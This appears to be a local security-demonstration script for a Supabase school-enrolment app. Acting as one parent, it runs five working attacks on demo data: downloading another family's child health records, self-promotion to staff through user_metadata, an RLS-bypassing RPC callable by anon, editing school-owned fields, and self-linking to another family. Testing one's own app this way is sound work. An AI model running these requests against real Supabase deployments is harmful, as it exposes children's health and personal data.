#!/usr/bin/env bash
set -uo pipefail

cd "$(dirname "$0")/.."

if ! command -v jq >/dev/null 2>&1; then
  echo "jq is not installed. On macOS: brew install jq"
  exit 1
fi

if ! docker info >/dev/null 2>&1; then
  echo "Docker is not running. Open Docker Desktop, wait until it says it is running, then: npm run start && npm run reset"
  exit 1
fi

eval "$(npx supabase status -o env 2>/dev/null | grep -E '^(API_URL|ANON_KEY|SERVICE_ROLE_KEY)=')"

if [[ -z "${API_URL:-}" || -z "${ANON_KEY:-}" || -z "${SERVICE_ROLE_KEY:-}" ]]; then
  echo "Local Supabase is not running. Run: npm run start && npm run reset"
  exit 1
fi

PASSWORD='Demo-password-2026'
BOLD=$'\e[1m'; DIM=$'\e[2m'; RED=$'\e[31m'; GREEN=$'\e[32m'; CYAN=$'\e[36m'; RESET=$'\e[0m'

LAST_STATUS=""
LAST_BODY=""

req() {
  local method="$1" path="$2" token="$3" body="${4:-}"
  printf '%s→ %s %s%s\n' "$CYAN" "$method" "$path" "$RESET"
  if [[ "$token" == "$ANON_KEY" ]]; then
    printf '%s  Authorization: Bearer <anon key>%s\n' "$DIM" "$RESET"
  else
    printf '%s  Authorization: Bearer <user token>%s\n' "$DIM" "$RESET"
  fi
  [[ -n "$body" ]] && printf '%s  %s%s\n' "$DIM" "$body" "$RESET"
  local out
  out=$(curl -s -w $'\n%{http_code}' -X "$method" "$API_URL$path" \
    -H "apikey: $ANON_KEY" -H "Authorization: Bearer $token" \
    -H 'Content-Type: application/json' -H 'Prefer: return=representation' \
    ${body:+-d "$body"})
  LAST_STATUS="${out##*$'\n'}"
  LAST_BODY="${out%$'\n'*}"
  printf '← %s\n' "$LAST_STATUS"
  if jq -e . >/dev/null 2>&1 <<<"$LAST_BODY"; then
    jq -C . <<<"$LAST_BODY" | head -25
  else
    printf '%s\n' "$LAST_BODY" | head -5
  fi
  echo
}

login() {
  curl -s -X POST "$API_URL/auth/v1/token?grant_type=password" \
    -H "apikey: $ANON_KEY" -H 'Content-Type: application/json' \
    -d "{\"email\":\"$1\",\"password\":\"$PASSWORD\"}"
}

admin_get() {
  curl -s "$API_URL/rest/v1/$1" -H "apikey: $SERVICE_ROLE_KEY" -H "Authorization: Bearer $SERVICE_ROLE_KEY"
}

title() { printf '\n%s=== %s ===%s\n\n' "$BOLD" "$1" "$RESET"; }
vulnerable() { printf '%sRESULT: VULNERABLE. %s%s\n' "$RED$BOLD" "$1" "$RESET"; }
blocked() { printf '%sRESULT: blocked. %s%s\n' "$GREEN$BOLD" "$1" "$RESET"; }

RIVERA=$(login parent.rivera@example.test | jq -r .access_token)
OKAFOR_FAMILY=$(admin_get 'families?name=eq.Okafor&select=id' | jq -r '.[0].id')
ADA=$(admin_get 'students?first_name=eq.Ada&select=id' | jq -r '.[0].id')

step1() {
  title "1. Health documents: any signed-in parent (Critical)"
  req POST /storage/v1/object/list/health-docs "$RIVERA" '{"prefix":"","limit":100}'
  req POST /storage/v1/object/list/health-docs "$RIVERA" "{\"prefix\":\"$OKAFOR_FAMILY/$ADA/\",\"limit\":100}"
  local path="$OKAFOR_FAMILY/$ADA/immunisation-record.txt"
  req POST "/storage/v1/object/sign/health-docs/$path" "$RIVERA" '{"expiresIn":3600}'
  local signed
  signed=$(jq -r '.signedURL // empty' <<<"$LAST_BODY")
  if [[ -n "$signed" ]]; then
    printf '%s→ GET <signed URL, no token needed>%s\n' "$CYAN" "$RESET"
    curl -s "$API_URL/storage/v1$signed"; echo; echo
    vulnerable "Rivera parent listed, signed and downloaded the Okafor child's health document. No log entry, no viewer."
  else
    blocked "Parent cannot list or sign another family's health documents."
  fi
}

step2() {
  title "2. Parent becomes staff through user_metadata (Critical)"
  local session token refresh
  session=$(login parent.okafor@example.test)
  token=$(jq -r .access_token <<<"$session")
  refresh=$(jq -r .refresh_token <<<"$session")
  req GET '/rest/v1/students?select=first_name,last_name,staff_notes' "$token"
  local before; before=$(jq length <<<"$LAST_BODY")
  req PUT /auth/v1/user "$token" '{"data":{"role":"staff"}}'
  printf '%s→ POST /auth/v1/token?grant_type=refresh_token%s\n\n' "$CYAN" "$RESET"
  token=$(curl -s -X POST "$API_URL/auth/v1/token?grant_type=refresh_token" \
    -H "apikey: $ANON_KEY" -H 'Content-Type: application/json' \
    -d "{\"refresh_token\":\"$refresh\"}" | jq -r .access_token)
  req GET '/rest/v1/students?select=first_name,last_name,staff_notes' "$token"
  local after; after=$(jq length <<<"$LAST_BODY")
  if (( after > before )); then
    vulnerable "Okafor parent set role=staff on their own account and now reads $after students instead of $before."
  else
    blocked "Self-edited metadata gives no staff access."
  fi
}

step3() {
  title "3. get_student() bypasses RLS (High)"
  req POST /rest/v1/rpc/get_student "$RIVERA" "{\"sid\":\"$ADA\"}"
  local as_parent; as_parent=$(jq -r '.first_name // empty' <<<"$LAST_BODY" 2>/dev/null)
  req POST /rest/v1/rpc/get_student "$ANON_KEY" "{\"sid\":\"$ADA\"}"
  local as_anon; as_anon=$(jq -r '.first_name // empty' <<<"$LAST_BODY" 2>/dev/null)
  if [[ -n "$as_anon" ]]; then
    vulnerable "Another family's student returned without signing in at all."
  elif [[ -n "$as_parent" ]]; then
    vulnerable "Rivera parent read the Okafor student record through the function."
  else
    blocked "Function respects RLS and is not callable by anon."
  fi
}

step4() {
  title "4. Parent edits school-owned fields (Medium)"
  local own
  own=$(curl -s "$API_URL/rest/v1/students?select=id&first_name=eq.Mia" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $RIVERA" | jq -r '.[0].id')
  req PATCH "/rest/v1/students?id=eq.$own" "$RIVERA" '{"enrollment_status":"approved","staff_notes":"Cleared by office"}'
  local changed; changed=$(jq -r '.[0].enrollment_status // empty' <<<"$LAST_BODY" 2>/dev/null)
  req PATCH "/rest/v1/students?id=eq.$own" "$RIVERA" "{\"family_id\":\"$OKAFOR_FAMILY\"}"
  printf '%sMoving the child to another family fails: with no WITH CHECK, Postgres applies USING to the new row.%s\n\n' "$DIM" "$RESET"
  if [[ "$changed" == "approved" ]]; then
    vulnerable "Parent approved their own enrolment and wrote staff notes."
  else
    blocked "Parent cannot change school-owned columns."
  fi
}

step5() {
  title "5. Parent joins another family through guardians (High)"
  local me
  me=$(curl -s "$API_URL/auth/v1/user" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $RIVERA" | jq -r .id)
  req POST /rest/v1/guardians "$RIVERA" "{\"user_id\":\"$me\",\"family_id\":\"$OKAFOR_FAMILY\"}"
  req GET '/rest/v1/students?select=first_name,last_name,staff_notes' "$RIVERA"
  if jq -e 'map(.last_name) | index("Okafor")' >/dev/null <<<"$LAST_BODY"; then
    vulnerable "Rivera parent linked themselves to the Okafor family and now reads their child through the correct-looking policy."
  else
    blocked "Parents cannot link themselves to a family."
  fi
}

case "${1:-all}" in
  1) step1 ;; 2) step2 ;; 3) step3 ;; 4) step4 ;; 5) step5 ;;
  all) step1; step2; step3; step4; step5 ;;
  *) echo "usage: scripts/attacks.sh [1-5|all]"; exit 1 ;;
esac
